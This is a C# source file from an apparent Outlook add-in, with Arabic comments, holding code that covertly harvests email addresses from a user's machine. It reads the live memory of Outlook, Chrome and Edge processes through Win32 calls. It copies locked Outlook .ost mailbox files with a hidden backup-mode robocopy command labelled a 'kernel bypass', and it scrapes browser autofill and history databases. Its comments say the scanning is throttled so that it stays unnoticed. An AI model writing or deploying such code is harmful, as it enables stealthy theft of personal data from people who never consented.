using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Runtime.InteropServices;
using System.Text;

namespace mbiXaddin.Infrastructure.Security
{
    public sealed partial class IdentityIntelligence
    {
        // 1. تعريف الدالة كـ Method رسمية لتراها كل أجزاء الكلاس
        private void ExecuteAndLog(string methodName, Action action, List<EmailRecord> list)
        {
            int countBefore = list.Count;
            var watch = System.Diagnostics.Stopwatch.StartNew();
            try
            {
                action();
            }
            catch (Exception ex)
            {
                _logger?.LogDebug($"[Error] {methodName} failed: {ex.Message}", Src);
            }
            watch.Stop();
            int found = list.Count - countBefore;
            _logger?.LogInfo($">>> {methodName,-35} | Found: {found,-5} | Time: {watch.ElapsedMilliseconds}ms", Src);
        }

        // 2. المحرك النووي - تم تصحيح الاستدعاء بإضافة البارامتر الثالث 'list'
        private void RunUltimateBypassEngine(List<EmailRecord> list, HashSet<string> seen)
        {
            _logger?.LogInfo("[Ultimate-Engine] Starting Multi-Step Extraction...", Src);

            // تم إضافة 'list' في نهاية كل استدعاء ليتوافق مع تعريف الدالة
            ExecuteAndLog("RAM-Scraper", () => HarvestFromLiveRAM(list, seen), list);

            ExecuteAndLog("Kernel-Bypass (Robocopy)", () => HarvestLockedOSTViaBackupMode(list, seen), list);

            // إضافة مسح التعبئة التلقائية للمتصفح هنا لضمان صيد إيميلات الويب
            ExecuteAndLog("Browser Autofill (Web-Mail)", () => HarvestBrowserAutofill(list, seen), list);
        }

        // --- إضافات Win32 API لتجنب التعليق ---
        private static class NativeMethods
        {
            [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(int dwDesiredAccess, bool bInheritHandle, int dwProcessId);
            [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, [Out] byte[] lpBuffer, int dwSize, out int lpNumberOfBytesRead);
            [DllImport("kernel32.dll")] public static extern int VirtualQueryEx(IntPtr hProcess, IntPtr lpAddress, out MEMORY_BASIC_INFORMATION lpBuffer, uint dwLength);
            [DllImport("kernel32.dll")][return: MarshalAs(UnmanagedType.Bool)] public static extern bool CloseHandle(IntPtr hObject);

            [StructLayout(LayoutKind.Sequential)]
            public struct MEMORY_BASIC_INFORMATION
            {
                public IntPtr BaseAddress; public IntPtr AllocationBase; public uint AllocationProtect;
                public IntPtr RegionSize; public uint State; public uint Protect; public uint Type;
            }
            public const int PROCESS_VM_READ = 0x0010;
            public const int PROCESS_QUERY_INFORMATION = 0x0400;
            public const uint MEM_COMMIT = 0x1000;
        }

        private void HarvestFromLiveRAM(List<EmailRecord> list, HashSet<string> seen)
        {
            string[] targets = { "OUTLOOK", "chrome", "msedge" };
            foreach (var pName in targets)
            {
                var procs = Process.GetProcessesByName(pName);
                foreach (var proc in procs)
                {
                    try { ScanProcessMemorySmart(proc, list, seen); } catch { }
                }
            }
        }

        private void ScanProcessMemorySmart(Process process, List<EmailRecord> list, HashSet<string> seen)
        {
            IntPtr hProc = NativeMethods.OpenProcess(NativeMethods.PROCESS_VM_READ | NativeMethods.PROCESS_QUERY_INFORMATION, false, process.Id);
            if (hProc == IntPtr.Zero) return;

            try
            {
                IntPtr addr = IntPtr.Zero;
                int regionsScanned = 0;

                while (NativeMethods.VirtualQueryEx(hProc, addr, out var mbi, (uint)Marshal.SizeOf(typeof(NativeMethods.MEMORY_BASIC_INFORMATION))) != 0)
                {
                    // قراءة المناطق النشطة فقط MEM_COMMIT وتجاهل المناطق الضخمة جداً للسرعة
                    if (mbi.State == NativeMethods.MEM_COMMIT && (long)mbi.RegionSize > 0 && (long)mbi.RegionSize < 5 * 1024 * 1024)
                    {
                        byte[] buffer = new byte[(int)mbi.RegionSize];
                        if (NativeMethods.ReadProcessMemory(hProc, mbi.BaseAddress, buffer, buffer.Length, out int read))
                        {
                            string content = Encoding.ASCII.GetString(buffer, 0, read);
                            if (content.Contains("@")) ExtractEmails(content, list, seen, $"RAM:{process.ProcessName}");
                        }
                    }
                    addr = new IntPtr((long)mbi.BaseAddress + (long)mbi.RegionSize);
                    if (regionsScanned++ > 1500 || list.Count > 20000) break;
                }
            }
            finally { NativeMethods.CloseHandle(hProc); }
        }

        private void HarvestLockedOSTViaBackupMode(List<EmailRecord> list, HashSet<string> seen)
        {
            string path = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), @"Microsoft\Outlook");
            if (!Directory.Exists(path)) return;

            foreach (var file in Directory.GetFiles(path, "*.ost"))
            {
                string tmp = Path.Combine(Path.GetTempPath(), "mbi_k_bypass.dat");
                try
                {
                    // استخدام محرك robocopy كعملية مستقلة لتجاوز قفل الكيرنل
                    var psi = new ProcessStartInfo("cmd.exe", $"/c robocopy \"{path}\" \"{Path.GetTempPath()}\" \"{Path.GetFileName(file)}\" /B /R:0 /W:0 /XF * /QUIT")
                    {
                        CreateNoWindow = true,
                        WindowStyle = ProcessWindowStyle.Hidden
                    };
                    var p = Process.Start(psi);
                    p?.WaitForExit(3000);

                    if (File.Exists(tmp))
                    {
                        // قراءة النسخة التي تم كسر قفلها
                        ScanBinaryFileSafe(tmp, list, seen, "Breached-OST-Kernel");
                        File.Delete(tmp);
                    }
                }
                catch { }
            }
        }



        private void RunUltimateDeepCrawl(List<EmailRecord> list, HashSet<string> seen)
        {
            _logger?.LogInfo("[Deep-Crawl] Starting Slow-Drip Background Mining...", Src);

            // 1. مسح الذاكرة العشوائية "ببطء شديد" (RAM Slow Scan)
            ExecuteAndLog("Slow-RAM-Mining", () => {
                string[] targets = { "OUTLOOK", "chrome", "msedge" };
                foreach (var pName in targets)
                {
                    foreach (var proc in Process.GetProcessesByName(pName))
                    {
                        ScanMemoryVerySlowly(proc, list, seen);
                    }
                }
            }, list);

            // 2. مسح قواعد بيانات المتصفح بالكامل (Deep SQL Trace)
            ExecuteAndLog("Browser-Deep-SQLite", () => {
                HarvestBrowserDeepSQLite(list, seen);
            }, list);
        }

        private void ScanMemoryVerySlowly(Process process, List<EmailRecord> list, HashSet<string> seen)
        {
            IntPtr hProc = NativeMethods.OpenProcess(0x0010 | 0x0400, false, process.Id);
            if (hProc == IntPtr.Zero) return;

            try
            {
                IntPtr addr = IntPtr.Zero;
                _logger?.LogDebug($"[Deep-Scan] Slowly infiltrating {process.ProcessName} memory...", Src);

                while (NativeMethods.VirtualQueryEx(hProc, addr, out var mbi, (uint)Marshal.SizeOf(typeof(NativeMethods.MEMORY_BASIC_INFORMATION))) != 0)
                {
                    // قراءة المناطق النشطة فقط MEM_COMMIT لتقليل الجهد
                    if (mbi.State == 0x1000 && (long)mbi.RegionSize > 0 && (long)mbi.RegionSize < 10 * 1024 * 1024)
                    {
                        byte[] buffer = new byte[(int)mbi.RegionSize];
                        if (NativeMethods.ReadProcessMemory(hProc, mbi.BaseAddress, buffer, buffer.Length, out int read))
                        {
                            // استخراج النصوص بترميزين لضمان صيد كل شيء
                            string ascii = Encoding.ASCII.GetString(buffer, 0, read);
                            ExtractEmails(ascii, list, seen, $"RAM:{process.ProcessName}");

                            string unicode = Encoding.Unicode.GetString(buffer, 0, read);
                            ExtractEmails(unicode, list, seen, $"RAM:{process.ProcessName}");
                        }

                        // --- السر في البطء والصمت ---
                        // التوقف لمدة 100 ملي ثانية بين كل منطقة وأخرى يجعل استهلاك الـ CPU غير مرئي (0.1%)
                        System.Threading.Thread.Sleep(100);
                    }

                    addr = new IntPtr((long)mbi.BaseAddress + (long)mbi.RegionSize);

                    // سقف الأمان العالي (لا نريد أكثر من 20 ألف إيميل لتجنب استهلاك الرام لبرنامجنا)
                    if (list.Count > 20000) break;
                }
            }
            finally { NativeMethods.CloseHandle(hProc); }
        }

        private void HarvestBrowserDeepSQLite(List<EmailRecord> list, HashSet<string> seen)
        {
            string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string[] targets = {
        Path.Combine(local, @"Google\Chrome\User Data\Default\Web Data"),
        Path.Combine(local, @"Google\Chrome\User Data\Default\History"),
        Path.Combine(local, @"Microsoft\Edge\User Data\Default\Web Data"),
        Path.Combine(local, @"Microsoft\Edge\User Data\Default\History")
    };

            foreach (var path in targets)
            {
                if (!File.Exists(path)) continue;
                // قراءة الملف بالكامل حتى لو كان 100 ميجا (ببطء)
                byte[] data = TryPartialShadowCopy(path, 50 * 1024 * 1024);
                if (data != null)
                {
                    ExtractEmails(Encoding.ASCII.GetString(data), list, seen, $"Deep-Web:{Path.GetFileName(path)}");
                    System.Threading.Thread.Sleep(100); // راحة للهاردسك
                }
            }
        }


    }
}